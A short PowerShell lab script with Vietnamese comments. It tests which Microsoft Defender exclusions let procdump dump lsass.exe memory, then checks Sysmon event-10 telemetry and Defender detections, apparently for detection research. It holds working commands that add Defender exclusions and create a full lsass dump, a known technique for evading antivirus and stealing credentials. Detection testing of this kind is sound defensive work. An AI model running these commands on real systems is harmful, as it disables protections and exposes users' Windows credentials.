# Thu nghiem: muc noi Defender toi thieu nao cho procdump dump duoc lsass. Chay procdump TRUC TIEP
# (khong qua cmd wrapper). Dung ngay khi co dump, de lai bang chung muc nao da du.
#   level = path   : chi Add-MpPreference -ExclusionPath C:\Velolab\lab (dung nhu design viet)
#   level = proc   : them -ExclusionProcess procdump.exe
# Khong cham toi DisableBehaviorMonitoring (can nguoi dung quyet).
param([string]$Level = 'path')
$ErrorActionPreference = 'Continue'
$pd  = 'C:\AtomicRedTeam\ExternalPayloads\procdump.exe'
$lab = 'C:\Velolab\lab'
$out = 'C:\Velolab\lab\lsass_dump.dmp'
New-Item -ItemType Directory $lab -Force | Out-Null
Remove-Item $out -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath $lab
if ($Level -eq 'proc') { Add-MpPreference -ExclusionProcess $pd }
"--- ExclusionPath: $((Get-MpPreference).ExclusionPath -join '; ')"
"--- ExclusionProcess: $((Get-MpPreference).ExclusionProcess -join '; ')"
$t0 = [DateTime]::UtcNow
"T0=$($t0.ToString('o'))"
try {
    $p = Start-Process -FilePath $pd -ArgumentList '-accepteula','-ma','lsass.exe',$out -Wait -PassThru -NoNewWindow -ErrorAction Stop
    "procdump ExitCode=$($p.ExitCode)"
} catch { "LOI chay procdump: $($_.Exception.Message)" }
Start-Sleep 4
'--- file dump tren dia'
if (Test-Path $out) {
    $i = Get-Item $out
    $b = Get-Content $out -Encoding Byte -TotalCount 4
    "DUMP CO: $($i.Length) byte, 4 byte dau = $([System.Text.Encoding]::ASCII.GetString($b))"
} else { 'DUMP KHONG CO (Defender van chan)' }
'--- EID 10 lsass moi (sau T0)'
$e = Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -MaxEvents 200 |
    Where-Object { $_.Id -eq 10 -and $_.Message -match 'lsass' -and $_.TimeCreated.ToUniversalTime() -ge $t0 }
"so EID 10 lsass moi: $($e.Count)"
$e | Select-Object -First 2 TimeCreated,
    @{n='Src';e={($_.Message -split "`n" | Select-String 'SourceImage:').ToString().Trim()}},
    @{n='Granted';e={($_.Message -split "`n" | Select-String 'GrantedAccess:').ToString().Trim()}} | Format-List
'--- Defender phat hien HackTool trong 3 phut qua'
Get-MpThreatDetection | Where-Object { $_.InitialDetectionTime -gt (Get-Date).AddMinutes(-3) } |
    Select-Object -First 3 InitialDetectionTime, ThreatID | Format-List
